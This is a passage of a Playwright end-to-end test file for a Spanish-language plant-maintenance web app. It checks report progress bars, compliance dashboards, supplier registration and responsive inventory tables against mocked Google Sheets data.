        h.push(h[0].map(c => ({ Fecha: DIA, Hora: '10:00 a.m.', Compresor: 'Compresor de Baja Presión #1', Estado: 'Activo' })[c] || ''));
        red.falla = true; await p.evaluate(() => _avanceRefrescar()); await p.waitForTimeout(400);
        out.sinSenal = (await barra(p)).cuenta;
        red.falla = false; await p.clock.setFixedTime(new Date(DIA + 'T10:32:00-05:00')); await p.evaluate(() => { _cacheFilasPorHoja = null; _avanceRefrescar(); }); await p.waitForTimeout(700);
        out.deOtro = (await barra(p)).cuenta;
        // En la portada, la misma cuenta.
        await p.evaluate(() => irAPortada('cronograma')); await p.waitForTimeout(500);
        out.portada = await p.evaluate(() => document.querySelector('[data-crontab="compresores"] .tile-texto').innerText);
        // Vibraciones: sube con cada bomba que se llena; al cerrar la semana queda hecho.
        await abrir(p, 'z1vib');
        out.vib = [(await barra(p)).cuenta];
        await p.selectOption('#z1vib_0_VibEstado', 'OFF'); await p.selectOption('#z1vib_1_VibEstado', 'ON'); await p.waitForTimeout(150);
        out.vib.push((await barra(p)).cuenta);
        await p.evaluate(() => document.querySelectorAll('#z1vib_1_bomba [data-campo-col] input').forEach(x => { x.value = '1'; x.dispatchEvent(new Event('input', { bubbles: true })); })); await p.waitForTimeout(150);
        out.vib.push((await barra(p)).cuenta, (await barra(p)).cuando, (await barra(p)).faltan);
        await abrir(p, 'temporal'); out.temporal = await barra(p);
        await ctx.close();
        return { ...out, errs };
      })(),
      (async () => {
        // Con la ventana cerrada: cuáles quedaron, sin botones. Un secador fuera de servicio no cuenta.
        const { ctx, p, errs } = await entrar(cel, 'zipaquira', DIA + 'T12:20:00-05:00', {
          secadores: eq => [...eq.map(e => [VIEJO, '10:00 a.m.', e]), ...eq.slice(0, 7).map(e => [AYER, '10:00 a.m.', e]), ...eq.slice(0, 5).map(e => [DIA, '10:00 a.m.', e])],
          decorado: eq => eq.map(e => [DIA, '10:00 a.m.', e]),
        });
        await abrir(p, 'secadores'); const out = { secadores: await barra(p) };
        await abrir(p, 'decorado'); out.decorado = await barra(p); out.completo = await p.evaluate(() => document.querySelector('#cronSub-decorado > .avance-reporte').classList.contains('completo'));
        await ctx.close();
        return { ...out, errs };
      })(),
      (async () => {
        // Máquinas de Formación, por día: con otra fecha en el formulario se cuenta ese día.
        const { ctx, p, errs, fake, id } = await entrar(cel, 'zipaquira', DIA + 'T10:20:00-05:00', {
          formacion: eq => [[VIEJO, '08:00', eq[0]], [AYER, '08:00', eq[0]], [AYER, '08:10', eq[1]], [AYER, '08:20', eq[2]], [DIA, '08:00', eq[0]]],
        });
        await abrir(p, 'formacion'); const out = { hoy: await barra(p) };
        await p.fill('#rmf_fecha', AYER); await p.waitForTimeout(150); out.ayer = await barra(p);
        await p.tap('.avance-equipo.falta >> nth=0'); await p.waitForTimeout(200);
        out.guardado = await p.evaluate(async () => {
          document.getElementById('rmf_tecnico').selectedIndex = 1;
          Object.entries({ rmf_referencia: 'R1', rmf_seccion: '1', rmf_cavidades: '2', rmf_velocidad: '10' }).forEach(([k, v]) => { document.getElementById(k).value = v; });
          await guardarReporteMaquinasFormacion(); return document.getElementById('rmf_msg').textContent;
        });
        await p.fill('#rmf_fecha', AYER); await p.waitForTimeout(150); out.trasGuardar = (await barra(p)).cuenta;
        out.fila = fake.hoja(id, 'ReporteMaquinasFormacion').at(-1).includes('E4');
        await abrir(p, 'presiondrycooler'); out.presion = await barra(p);
        await ctx.close();
        return { ...out, errs };
      })(),
      (async () => {
        const { ctx, p, errs } = await entrar(cel, 'zipaquira2', DIA + 'T10:20:00-05:00', { compresores: eq => eq.slice(0, 3).map(e => [DIA, '', e]) });
        await abrir(p, 'compresores'); const out = { recogida: await barra(p) };
        await p.tap('.avance-equipo.ver'); await p.waitForTimeout(200); const t = await barra(p);
        out.todos = [t.listos.split(',').length, t.faltan.split(',').length, t.ver].join('|');
        // Una lista pedida en otra sede (sus hojas se llaman igual) no cambia la cuenta; un fallo de la barra no daña la carga.
        out.otraSede = await p.evaluate(() => { const o = window._avancePintar; _avanceConLaLista('zipaquira', 'ReporteCompresores', []); window._avancePintar = () => { throw new Error('x'); };
          let fallo = ''; try { _avanceConLaLista('zipaquira2', 'ReporteCompresores', []); } catch (e) { fallo = e.message; } window._avancePintar = o; return document.querySelector('#cronSub-compresores .avance-cuenta').innerText + '|' + fallo; });
        await ctx.close();
        return { ...out, errs };
      })(),
      (async () => {
        const { ctx, p, errs } = await entrar({ viewport: { width: 1366, height: 800 } }, 'peru', DIA + 'T10:20:00-05:00', { ldry: eq => eq.slice(0, 1).map(e => [DIA, '', e]) });
        await abrir(p, 'ldry'); const out = { ldry: await barra(p) };
        await p.click('.avance-equipo.falta >> nth=0'); await p.waitForTimeout(200);
        out.elegido = await p.evaluate(() => [document.getElementById('ldry_equipo').value, !!document.querySelector('#ldry_campos input, #ldry_campos select')].join('|'));
        await abrir(p, 'formacion'); await p.clock.setFixedTime(new Date(DIA + 'T10:21:00-05:00')); await p.evaluate(() => _avancePintar()); out.formacion = await barra(p);
        await ctx.close();
        return { ...out, errs };
      })(),
    ]);
    check('Avance de un reporte: dentro de Compresores va la barra con cuántos van en esta ventana, los listos y los que faltan',
      z1.abre.cuenta === '3 de 7 compresores' && z1.abre.cuando === 'Ventana de las 10:00 a.m., faltan 4' && z1.abre.ancho === '43%' && z1.abre.listos === 'Alta #1,Alta #2,Alta #3' && z1.abre.faltan === 'Baja #1,Baja #2,Baja #3,Baja #4' && z1.titulo === 'Compresores', [z1.abre, z1.titulo]);
    check('Avance de un reporte: tocar uno que falta lo deja elegido con la hora de la ventana, y no borra sin preguntar lo que se escribió de otro',
      z1.elegido === 'Compresor de Baja Presión #2|10:00 a.m.|true|Baja #2' && z1.pregunta === '2|¿Pasar a Baja #4? Ya escribiste mediciones de Baja #2 y no las has guardado.|Compresor de Baja Presión #2|Compresor de Baja Presión #4', [z1.elegido, z1.pregunta]);
    check('Avance de un reporte: al guardar un equipo sube en el momento, aunque la lista no se pueda volver a leer, y dice cuál sigue',
      /guardado/.test(z1.guardado[0]) && JSON.stringify(z1.guardado.slice(1)) === JSON.stringify(['4 de 7 compresores', '57%', 'Seguir con Baja #1']) && z1.despues.cuenta === '4 de 7 compresores' && z1.despues.faltan === 'Baja #1,Baja #2,Baja #3'
      && z1.sigue === 'Compresor de Baja Presión #1|false', [z1.guardado, z1.despues, z1.sigue]);
    check('Avance de un reporte: lo que reporta otro técnico llega solo, sin señal se queda como iba, y la portada dice lo mismo', z1.sinSenal === '4 de 7 compresores' && z1.deOtro === '5 de 7 compresores' && z1.portada === 'Ahora 5 de 7', [z1.sinSenal, z1.deOtro, z1.portada]);
    check('Avance de un reporte (celular): cabe a 360 px con una letra más ancha y los botones se atinan con el dedo', z1.seSale === '0,0,0', z1.seSale);
    check('Avance de las vibraciones: sube con cada bomba que se llena (una en ON, con todas sus medidas)', JSON.stringify(z1.vib.slice(0, 3)) === JSON.stringify(['0 de 8 bombas', '1 de 8 bombas', '2 de 8 bombas']) && /un solo reporte/.test(z1.vib[3]) && z1.vib[4] === '' && z1.temporal === null, [z1.vib, z1.temporal]);
    check('Avance con la ventana cerrada: dice cuáles quedaron, cuál abre después y qué equipo no cuenta; el que quedó completo se ve completo',
      cerrada.secadores.cuenta === '5 de 7 secadores' && cerrada.secadores.cuando === 'La ventana de las 10:00 a.m. ya cerró. La próxima abre a las 2:00 p.m.' && cerrada.secadores.faltan === '' && cerrada.secadores.quedaron === 'Friulair #3,Friulair #4'
      && cerrada.secadores.nota === 'Emergencia: sin reportes hace una semana, no cuenta.' && cerrada.decorado.cuenta === '2 de 2 compresores' && cerrada.completo, cerrada);
    check('Avance de Máquinas de Formación: por día, siempre sobre sus siete máquinas; con otra fecha cuenta ese día',
      dias.hoy.cuenta === '1 de 7 máquinas' && dias.hoy.cuando === 'Hoy faltan 6' && dias.ayer.cuenta === '3 de 7 máquinas' && dias.ayer.cuando === 'El 28/12 faltan 4' && /E4 guardado/.test(dias.guardado) && dias.trasGuardar === '4 de 7 máquinas' && dias.fila, dias);
    check('Avance de Presión Drycooler: es un solo reporte al día', dias.presion.cuenta === '0 de 1 reporte' && dias.presion.cuando === 'Hoy falta' && dias.presion.faltan === '', dias.presion);
    check('Avance con muchos equipos (Zipaquirá 2): los primeros que faltan y "Ver los 22"', z2.recogida.cuenta === '3 de 22 compresores' && z2.recogida.faltan.split(',').length === 6 && z2.recogida.ver === 'Ver los 22' && z2.todos === '3|19|', z2);
    check('Avance: la lista de un reporte pedida en otra sede no cambia la cuenta, y un fallo de la barra no daña la carga del reporte', z2.otraSede === '3 de 22 compresores|', z2.otraSede);
    check('Avance en Perú: por día y por equipo; sin lista de máquinas ni reportes no sale barra', peru.ldry.cuenta === '1 de 4 equipos' && peru.elegido.endsWith('|true') && peru.elegido[0] !== '|' && peru.formacion === null, peru);
    check('Avance de los reportes: sin errores de JS', [z1, cerrada, dias, z2, peru].every(x => x.errs.length === 0), [z1, cerrada, dias, z2, peru].map(x => x.errs));
  }

  // Dashboard de Reportes en Zipaquirá 2 (v267): el cumplimiento de cada
  // reporte y quién lo hizo, como en Zipaquirá 1; el turno, con su Entrega.
  {
    const { devices } = require('playwright');
    const HOY = '2026-12-29', AYER = '2026-12-28';
    const cel = { ...devices['iPhone 13'], viewport: { width: 360, height: 740 } };
    const fake = sheetsEnMemoria();
    const ctx = await b.newContext({ timezoneId: 'America/Bogota', serviceWorkers: 'block', ...cel });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    let demora = null;
    await ctx.route('**/sheets/v4/**', async r => { if (demora && /ReporteCompresores/.test(decodeURIComponent(r.request().url()))) await demora; return fake.route(r); });
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e).slice(0, 200))); p.on('dialog', d => d.dismiss());
    await p.clock.setFixedTime(new Date(HOY + 'T14:44:00-05:00'));
    await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(400);
    const entrar = (s, pag = p) => pag.evaluate(async s => {
      document.getElementById('loginOverlay')?.remove(); document.getElementById('pantallaCarga')?.remove();
      googleAccessToken = 'SESS.x'; usuarioRol = 'operario'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = s; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES[s].spreadsheetId;
      document.body.classList.add('autenticado'); _aplicarRolUI(); renderSidebarOperaciones(); _cacheFilasPorHoja = null;
      await _cargarGraficas(); Chart.defaults.animation = false;
      return GOOGLE_CONFIG.spreadsheetId;
    }, s);
    const id = await entrar('zipaquira2');
    const hoja = (eq, filas) => [['Codigo', 'Fecha', 'Hora', 'Tecnico', 'TecnicoOtro', eq, 'RegistradoPor', 'Estado'], ...filas.map(([f, t, e, otro, est], i) => ['X' + i, f, '', t, otro || '', e, 'Quien guardó', est || 'Activo'])];
    const largo = n => `${n} Fernando Prueba Ejemplo`;
    const [c1, c2] = await p.evaluate(() => _reportesConAvance()[0].equipos());
    fake.crear(id, 'ReporteCompresores', hoja('Compresor', [[AYER, 'Ana Prueba', c1], [AYER, 'Otras', c2, 'Pedro Escrito'], [HOY, 'Luis Prueba', c1], [HOY, 'Marta Borrada', c2, '', 'Eliminada'],
      // Un día con más gente de la que cabe.
      ...['A', 'B', 'C', 'D', 'E', 'F', 'G', 'H', 'I'].map(n => ['2026-12-27', largo(n), n < 'E' ? c1 : c2])]));
    fake.crear(id, 'ReporteMaquinasFormacion', hoja('Maquina', [[HOY, 'Rosa Prueba', 'B1']]));
    fake.crear(id, 'LecturasSecadores', hoja('Equipo', [[HOY, '', 'S1']]));
    fake.crear(id, 'LecturasBombasVacio', hoja('Equipo', [[AYER, 'Julia Prueba', 'V1']]));
    fake.crear(id, 'EntregaTurnoSala', [['Codigo', 'Fecha', 'TurnoId', 'TurnoNombre', 'EntregadoPor', 'RecibidoPor', 'Estado'],
      ['T1', AYER, 'manana', 'Mañana', 'Ana Prueba', 'Luis Prueba', 'Activo'], ['T2', AYER, 'tarde', 'Tarde', 'Luis Prueba', '', 'Eliminada'], ['T3', AYER, 'noche', 'Noche', 'Rosa Prueba', '', 'Activo']]);
    const abrir = async (pag = p) => { await pag.evaluate(() => showPanel('cronograma')); await pag.waitForTimeout(300); await pag.evaluate(() => cronMostrarSubTab('dashboard')); await pag.waitForTimeout(900); };
    const ver = (pag = p) => pag.evaluate(() => ({
      tarjetas: [...document.querySelectorAll('#cronSub-dashboard .card-head')].filter(x => x.offsetParent).map(x => x.innerText.replace(/\s+/g, ' ').trim()),
      turnos: document.getElementById('cronDashResumen').innerText.replace(/\s+/g, ' ').trim(), compresores: document.getElementById('rc_cumpResumen').innerText.replace(/\s+/g, ' ').trim(),
      ancho: document.documentElement.scrollWidth - innerWidth }));
    const dice = (nombre, etiqueta, pag = p) => pag.evaluate(([n, e]) => { const g = window[n], i = g ? g.data.labels.indexOf(e) : -1;
      return i < 0 ? null : [].concat(g.options.plugins.tooltip.callbacks.label({ dataIndex: i, raw: g.data.datasets[0].data[i] })).map(x => x.trim()).join('|'); }, [nombre, etiqueta]);
    await abrir();
    const z2 = await ver();
    const quien = { ayer: await dice('_chartCumplimientoRc', '28/12'), hoy: await dice('_chartCumplimientoRc', '29/12'), muchos: await dice('_chartCumplimientoRc', '27/12'),
      formacion: await dice('_chartCumplimientoRmf', '29/12'), secadores: await dice('_chartCumplimiento_z2sec', '29/12'), bombas: await dice('_chartCumplimiento_z2vac', '28/12'), sin: await dice('_chartCumplimiento_z2vac', '29/12') };
    const turno = { manana: await dice('_chartCumplimientoTurnos', 'Mañana · 28/12'), tarde: await dice('_chartCumplimientoTurnos', 'Tarde · 28/12'), noche: await dice('_chartCumplimientoTurnos', 'Noche · 28/12'),
      aTiempo: await dice('_chartCumplimientoTurnos', 'Mañana · 29/12') };
    // Con el dedo, a la altura del punto y no encima: sale, y cabe entero.
    const lienzo = p.locator('#chartCumplimientoRc'); await lienzo.scrollIntoViewIfNeeded();
    const caja = await lienzo.boundingBox();
    const x = await p.evaluate(() => { const g = window._chartCumplimientoRc; return g.scales.x.getPixelForValue(g.data.labels.indexOf('27/12')); });
    await lienzo.tap({ position: { x: x + 8, y: caja.height * 0.6 } }); await p.waitForTimeout(200);
    const toque = await p.evaluate(() => { const g = window._chartCumplimientoRc, t = g.tooltip; return [t.opacity, t.title[0], t.x >= 0 && t.x + t.width <= g.width, t.y >= 0 && t.y + t.height <= g.height].join(); });
    // A las 4 y cinco se cerró el turno de la mañana sin entrega.
    await p.clock.setFixedTime(new Date(HOY + 'T16:05:00-05:00')); await p.evaluate(() => renderDashboardCronograma()); await p.waitForTimeout(400);
    turno.cerrado = await dice('_chartCumplimientoTurnos', 'Mañana · 29/12');
    await p.evaluate(d => { document.getElementById('cronDashDesde').value = d; document.getElementById('cronDashDesde').dispatchEvent(new Event('change', { bubbles: true })); }, AYER); await p.waitForTimeout(600);
    const rango = await ver();
    // Se cambia de sede con la lectura en camino: no se pinta en la otra.
    let soltar; demora = new Promise(r => { soltar = r; });
    await p.evaluate(() => { _cacheFilasPorHoja = null; _renderTodosCumplimientosReportesTecnicos(); }); await p.waitForTimeout(150);
    await entrar('peru');
    await p.evaluate(() => { document.getElementById('rc_cumpResumen').textContent = 'de otra sede'; });
    demora = null; soltar(); await p.waitForTimeout(500);
    const tarde = await p.evaluate(() => document.getElementById('rc_cumpResumen').textContent);
    const p1 = await ctx.newPage(); p1.on('pageerror', e => errs.push('Zipa 1: ' + String(e).slice(0, 200)));
    await p1.clock.setFixedTime(new Date(HOY + 'T14:44:00-05:00'));
    await p1.goto(BASE, { waitUntil: 'load' }); await p1.waitForTimeout(400);
    fake.crear(await entrar('zipaquira', p1), 'ReporteMaquinasFormacion', hoja('Maquina', [[AYER, 'Ana Prueba', 'E1'], [AYER, 'Otras', 'E2', 'Pedro Escrito'], [HOY, 'Luis Prueba', 'E1'], [HOY, 'Marta Borrada', 'E2', '', 'Eliminada']]));
    await abrir(p1);
    const z1 = await ver(p1);
    z1.formacion = [await p1.evaluate(() => document.getElementById('rmf_cumpResumen').innerText.replace(/\s+/g, ' ').trim()), await dice('_chartCumplimientoRmf', '28/12', p1), await dice('_chartCumplimientoRmf', '29/12', p1),
      await p1.evaluate(() => _reportesMedidos().some(r => r.clave === 'formacion'))];
    await ctx.close();
    check('Dashboard de Zipaquirá 2: una tarjeta por reporte, como en Zipaquirá 1, más Máquinas de Formación y la Entrega de Turno',
      JSON.stringify(z2.tarjetas) === JSON.stringify(['Cumplimiento — Entrega de turno', 'Cumplimiento — Reporte compresores', 'Cumplimiento — Máquinas de Formación', 'Cumplimiento — Secadores', 'Cumplimiento — Bombas de Vacío'])
      && /^Cumplimiento: \d+% \(5 de 14 reportes · 2 equipos × 7 días\)$/.test(z2.compresores) && z2.ancho === 0, z2);
    check('Dashboard de Zipaquirá 2: cada punto dice quién hizo los reportes (el nombre escrito si fue "Otras", quien lo guardó si no hay técnico) y no cuenta los eliminados',
      quien.ayer === '✓ 2 de 2 equipos (100%)|Lo hicieron:|• Ana Prueba|• Pedro Escrito' && quien.hoy === '1 de 2 equipos (50%)|Lo hizo:|• Luis Prueba' && quien.formacion.endsWith('Lo hizo:|• Rosa Prueba')
      && quien.secadores.endsWith('• Quien guardó') && quien.bombas.endsWith('• Julia Prueba') && quien.sin === '✗ Ningún equipo reportado', quien);
    check('Dashboard (celular): tocar a la altura del punto muestra los nombres, uno por renglón, sin cortarse aunque sean muchos y largos', toque === '1,27/12,true,true' && quien.muchos.split('|').length === 9 && quien.muchos.endsWith('|y 3 más'), [toque, quien.muchos]);
    check('Dashboard de Zipaquirá 2: el turno se cumple con su entrega y dice quién entregó y quién recibió; el que está a tiempo no cuenta todavía',
      turno.manana === '✓ Turno entregado|Entregó: Ana Prueba|Recibió: Luis Prueba' && turno.tarde === '✗ Sin entrega de turno' && turno.noche === '✓ Turno entregado|Entregó: Rosa Prueba' && turno.aTiempo === null && turno.cerrado === '✗ Sin entrega de turno', turno);
    check('Dashboard de Zipaquirá 2: al cambiar las fechas cambian el turno y los reportes', rango.turnos === 'Mañana: 50% con entrega (1/2) Tarde: 0% con entrega (0/1) Noche: 100% con entrega (1/1)' && /\(3 de 4 reportes · 2 equipos × 2 días\)/.test(rango.compresores), rango);
    check('Dashboard: lo que llega tarde de otra sede no se pinta en la que está abierta', tarde === 'de otra sede', tarde);
    check('Dashboard de Zipaquirá 1: sigue con sus tarjetas y su cumplimiento de actividades', z1.tarjetas[0] === 'Cumplimiento de actividades por turno' && z1.tarjetas.length === 12 && /^Cumplimiento: 0%/.test(z1.compresores) && !z1.tarjetas.some(t => /Entrega/.test(t)) && /^Turno 1: /.test(z1.turnos), z1);
    check('Dashboard de Zipaquirá 1: Máquinas de Formación va por día y dice quién la hizo, sin darse por atrasada en la portada (v269)', z1.tarjetas[2] === 'Cumplimiento — Máquinas de Formación' && z1.ancho === 0
      && /^Cumplimiento: 21% \(3 de 14 reportes · 2 equipos × 7 días\)$/.test(z1.formacion[0]) && z1.formacion[1] === '✓ 2 de 2 equipos (100%)|Lo hicieron:|• Ana Prueba|• Pedro Escrito' && z1.formacion[2] === '1 de 2 equipos (50%)|Lo hizo:|• Luis Prueba' && z1.formacion[3] === false, z1);
    check('Dashboard de Zipaquirá 2: sin errores de JS', errs.length === 0, errs);
  }

  // Proveedores (v268): el tipo Herramienta, al registrar y en el filtro.
  {
    const fake = sheetsEnMemoria();
    const ctx = await b.newContext({ timezoneId: 'America/Bogota', serviceWorkers: 'block' });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    await ctx.route('**/sheets/v4/**', r => fake.route(r));
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e).slice(0, 200))); p.on('dialog', d => d.dismiss());
    await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(400);
    const id = await p.evaluate(() => {
      document.getElementById('loginOverlay')?.remove(); document.getElementById('pantallaCarga')?.remove();
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira2'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      document.body.classList.add('autenticado'); _aplicarRolUI(); inventarioOperacionActual = 'zipaquira2'; _cacheFilasPorHoja = null;
      return _invSpreadsheetId('zipaquira2');
    });
    fake.crear(id, 'Proveedores', [['Nombre', 'Contacto', 'CiudadPais', 'Direccion', 'Tipo', 'InsumoRepuestoServicio'], ['Filtros Prueba', '', '', '', 'Insumo', 'Filtros']]);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms)), valores = i => [...document.getElementById(i).options].map(o => o.value).join();
      const out = { listas: [valores('prov_tipo'), valores('provFiltroTipo'), document.getElementById('prov_tipo').value] };
      document.getElementById('prov_nombre').value = 'Llaves Prueba'; document.getElementById('prov_tipo').value = 'Herramienta';
      await invRegistrarProveedor(); await espera(400);
      out.msg = document.getElementById('provMsg').textContent.trim();
      const filas = t => { document.getElementById('provFiltroTipo').value = t; invFiltrarProveedores(); return [...document.querySelectorAll('#provTabla tbody tr')].map(f => f.cells[0].textContent + '/' + f.cells[4].textContent).join(); };
      out.tabla = [filas(''), filas('Herramienta'), filas('Insumo')];
      return out;
    });
    r.fila = fake.hoja(id, 'Proveedores').at(-1).slice(0, 5).join('|');
    await ctx.close();
    check('Proveedores: se puede registrar uno de tipo Herramienta y filtrarlo; Insumo sigue de primero',
      JSON.stringify(r.listas) === JSON.stringify(['Insumo,Repuesto,Servicio,Herramienta', ',Insumo,Repuesto,Servicio,Herramienta', 'Insumo']) && /registrado/.test(r.msg) && r.fila === 'Llaves Prueba||||Herramienta'
      && JSON.stringify(r.tabla) === JSON.stringify(['Filtros Prueba/Insumo,Llaves Prueba/Herramienta', 'Llaves Prueba/Herramienta', 'Filtros Prueba/Insumo']) && errs.length === 0, [r, errs]);
  }

  // Las tablas del Inventario se ven completas, sin correrlas de lado (v270).
  {
    const abrir = async (sede, ancho) => {
      const ctx = await b.newContext({ timezoneId: 'America/Bogota', serviceWorkers: 'block', viewport: { width: ancho, height: 760 } });
      await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
      await ctx.route('**/sheets/v4/**', r => r.fulfill({ status: 200, contentType: 'application/json', body: '{"values":[]}' }));
      const p = await ctx.newPage();
      const errs = []; p.on('pageerror', e => errs.push(String(e).slice(0, 200))); p.on('dialog', d => d.dismiss());
      await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(400);
      await p.evaluate(s => {
        document.getElementById('loginOverlay')?.remove(); document.getElementById('pantallaCarga')?.remove();
        googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
        operacionActual = s; operacionAutenticada = true; inventarioOperacionActual = s;
        document.body.classList.add('autenticado'); _aplicarRolUI(); renderSidebarOperaciones(); showPanel('inventario');
      }, sede);
      await p.waitForTimeout(300);
      for (const t of ['proveedores', 'servicios', 'stock']) { await p.evaluate(x => invMostrarSubTab(x), t); await p.waitForTimeout(400); }
      return { ctx, p, errs };
    };
    // Con Stock a la vista: Servicios y Proveedores se dibujan en su pestaña cerrada.
    const llenar = p => p.evaluate(() => {
      const st = (codigo, nombre, tipo, ubicacion, proveedor, stockMin, cantidad, precioUnitario, n = 1) => ({ codigo, nombre, tipo, unidad: 'Unidades', ubicacion, proveedor, stockMin, cantidad, precioUnitario, valorTotal: cantidad * precioUnitario, lotes: Array(n).fill({}) });
      invRenderTablaStock([st('RADIOS SALA 2', 'RADIOS DE COMUNICACION', 'Herramienta', 'SALA 2', 'CANAL DE PRUEBA EN COMUNICACIONES S.A.S', 1, 2, 1280500),
        st('0012345678', 'Filtro separador de aceite para compresor de tornillo 200 HP', 'Repuestos', 'Bodega principal, estante 4', 'Distribuidora Ejemplo de Repuestos Industriales S.A.S.', 12, 3, 18450900, 3)]);
      invRenderTablaServicios([{ codigo: 'SRV-01', nombre: 'Mantenimiento eléctrico', descripcion: 'Revisión del tablero, limpieza de contactores y prueba de arranque del compresor con informe', precioUnitario: 12500000, fecha: '2026-12-28', proveedor: 'Distribuidora Ejemplo de Repuestos Industriales S.A.S.' }]);
      _renderTablaProveedores([{ nombre: 'Distribuidora Ejemplo de Repuestos Industriales', contacto: '300 000 0000', ciudadPais: 'Bogotá, Colombia', direccion: 'Calle 1 # 2-3', tipo: 'Herramienta', insumo: 'Rodamientos y mangueras' },
        { nombre: 'Otro', contacto: '', ciudadPais: '', direccion: '', tipo: 'Insumo', insumo: 'Filtros' }]);
    });
    const medir = p => p.evaluate(() => ['invStockTabla', 'invServiciosTabla', 'provTabla'].map(id => { const c = document.getElementById(id), t = c.querySelector('table'); if (!c.clientWidth) return '';
      const borde = c.getBoundingClientRect().right; // la última celda de cada fila, dentro de la caja
      return (c.scrollWidth <= c.clientWidth && [...t.querySelectorAll('tbody tr')].every(f => { const x = f.lastElementChild.getBoundingClientRect(); return x.width > 20 && x.right <= borde + 1; }) ? 'cabe' : 'se corta') + (() => {
        if (!t.classList.contains('en-fichas')) return '';
        // ¿Hacían falta las fichas? La misma tabla, con sus columnas juntas, no cabe.
        t.classList.remove('en-fichas'); const falta = t.offsetWidth > c.clientWidth && t.classList.contains('columnas-juntas'); t.classList.add('en-fichas'); return falta ? ' fichas' : ' fichas de más'; })(); }).join(''));
    const anchos = [1920, 1495, 1366, 1280, 1100, 1024, 820, 768, 721, 720, 390];
    const porSede = await Promise.all(['zipaquira2', 'peru', 'soacha'].map(async sede => {
      const { ctx, p, errs } = await abrir(sede, 1495);
      await llenar(p); await p.waitForTimeout(200);
      const stock = [], otras = [];
      for (const w of anchos) { await p.setViewportSize({ width: w, height: 760 }); await p.waitForTimeout(120); stock.push(await medir(p)); }
      for (const t of ['servicios', 'proveedores']) for (const w of [1366, 1024, 768, 390]) {
        await p.setViewportSize({ width: w, height: 760 }); await p.evaluate(x => invMostrarSubTab(x), t); await p.waitForTimeout(350); await llenar(p); await p.waitForTimeout(120); otras.push(t + ' ' + w + ': ' + await medir(p));
      }
      const detalle = sede !== 'zipaquira2' ? null : await (async () => {
        await p.setViewportSize({ width: 1024, height: 760 }); await p.evaluate(() => invMostrarSubTab('stock')); await p.waitForTimeout(400); await llenar(p); await p.waitForTimeout(150);
        const f = () => p.evaluate(() => { const x = [...document.querySelectorAll('#invStockTabla tbody tr')][0]; return [...x.cells].map(c => c.dataset.rotulo).join(); });
        const rotulos = await f();
        // Vuelve a tabla sola al ensanchar, y con el menú cerrado cabe en el mismo ancho.
        await p.setViewportSize({ width: 1495, height: 760 }); await p.waitForTimeout(150);
        return { rotulos, vuelve: await medir(p), precios: await p.evaluate(() => [...document.querySelectorAll('#invStockTabla .sin-salto')].every(x => x.getClientRects().length === 1)) };
      })();
      await ctx.close();
      return { sede, stock, otras, detalle, errs };
    }));
    check('Inventario: la tabla de Stock se ve completa en todas las sedes, de 390 a 1920 px, sin correrla de lado', porSede.every(x => x.stock.every(m => /^cabe( fichas)?$/.test(m)) && x.stock.slice(0, 2).join() === 'cabe,cabe'), porSede.map(x => [x.sede, x.stock]));
    check('Inventario: si no alcanza el ancho cada producto es una ficha con todos sus datos y rótulos; al ensanchar vuelve a tabla, y los precios no se parten',
      porSede[0].stock[5] === 'cabe fichas' && porSede[0].stock.at(-1) === 'cabe' && porSede[0].detalle.rotulos === 'Código Siesa,Nombre,Tipo,Unidad,Ubicación,Proveedor,Stock Mín.,Stock Actual,Precio Unit.,Valor Total,Estado'
      && porSede[0].detalle.vuelve === 'cabe' && porSede[0].detalle.precios, porSede[0]);
    check('Inventario: Servicios y Proveedores tampoco se cortan', porSede.every(x => x.otras.every(m => /: cabe( fichas)?$/.test(m))), porSede.map(x => [x.sede, x.otras]));
    check('Inventario, tablas completas: sin errores de JS', porSede.every(x => x.errs.length === 0), porSede.map(x => x.errs));
  }

  {
    // Zipaquirá: la termografía (v272), por ubicación, los domingos. Con 187
    // temperaturas, la hoja nace con todas sus columnas.
    const fake = sheetsEnMemoria({ anchoFijo: true });
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    await p.setViewportSize({ width: 390, height: 844 });
    await p.clock.setFixedTime(new Date('2027-01-03T10:30:00-05:00')); // domingo
    const id1 = await p.evaluate(() => OPERACIONES.zipaquira.spreadsheetId);
    fake.crear(id1, 'Ordenes', [['Codigo'], ['x']]); // la hoja de la termografía todavía no existe
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const avisos = []; window.alert = m => avisos.push(String(m)); window.confirmarAccion = async () => true;
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      await showPanel('cronograma'); await espera(600);
      const limpio = t => t.replace(/\s+/g, ' ').trim(), tab = document.getElementById('cronTab-z1ter'), out = { avisos, pestana: _portadaNombreTab(tab), familia: _familiaReporte('Termografía')[0] };
      out.tarjeta0 = limpio(tab.textContent);
      cronMostrarSubTab('z1ter'); await espera(600);
      document.getElementById('z1ter_filtroDesde').value = '2027-01-01';
      const sel = document.getElementById('z1ter_equipo'), msg = () => document.getElementById('z1ter_msg').textContent;
